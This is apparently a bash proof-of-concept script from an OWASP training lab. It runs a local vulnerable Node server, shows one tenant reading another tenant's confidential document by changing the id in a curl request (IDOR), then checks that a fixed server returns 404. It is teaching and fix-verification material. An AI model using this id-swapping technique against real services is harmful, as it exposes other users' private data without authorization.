#!/usr/bin/env bash
# ARES OWASP Lab 001 — Broken Access Control (IDOR) — reproducible PoC
# Observable side effect: Alice (tenant Acme) reads Bob's CONFIDENTIAL document
# (tenant Globex) just by changing the document id. Fixed server returns 404.
#
# Scope: binds 127.0.0.1 only (ARES RoE localhost allowlist). Idempotent:
# picks a free-ish port, always tears the server down on exit.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4001}"
BASE="http://127.0.0.1:${PORT}"
SRV_PID=""
cleanup() { [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null || true; }
trap cleanup EXIT

wait_up() { for _ in $(seq 1 50); do curl -s -o /dev/null "$BASE/api/documents/1" -H 'Authorization: Bearer tok_alice' && return 0; sleep 0.1; done; return 1; }

run_target() { # $1 = src|fixed
  local dir="$1"
  PORT="$PORT" node "$dir/app.js" >/tmp/ares001_"$dir".log 2>&1 &
  SRV_PID=$!
  wait_up || { echo "server failed to start"; cat /tmp/ares001_"$dir".log; exit 1; }
}

echo "=================================================================="
echo " [VULNERABLE] starting src/app.js"
echo "=================================================================="
run_target src
echo "-- Alice reads her OWN document (id=1): expected, allowed"
curl -s "$BASE/api/documents/1" -H 'Authorization: Bearer tok_alice'; echo
echo "-- Alice reads BOB's document (id=2) across tenants: THE ATTACK"
ATTACK=$(curl -s "$BASE/api/documents/2" -H 'Authorization: Bearer tok_alice')
echo "$ATTACK"; echo
if echo "$ATTACK" | grep -q "CONFIDENTIAL: Globex"; then
  echo ">>> IDOR CONFIRMED: Alice exfiltrated Bob's confidential document."
else
  echo ">>> IDOR not reproduced"; exit 1
fi
kill "$SRV_PID" 2>/dev/null || true; wait "$SRV_PID" 2>/dev/null || true; SRV_PID=""; sleep 0.3

echo
echo "=================================================================="
echo " [FIXED] starting fixed/app.js"
echo "=================================================================="
run_target fixed
echo "-- Alice reads her OWN document (id=1): still allowed"
curl -s "$BASE/api/documents/1" -H 'Authorization: Bearer tok_alice'; echo
echo "-- Alice attempts BOB's document (id=2): must be denied"
DEF=$(curl -s -w ' [HTTP %{http_code}]' "$BASE/api/documents/2" -H 'Authorization: Bearer tok_alice')
echo "$DEF"; echo
if echo "$DEF" | grep -q 'not found'; then
  echo ">>> FIX VERIFIED: cross-tenant access denied (404)."
else
  echo ">>> FIX FAILED"; exit 1
fi
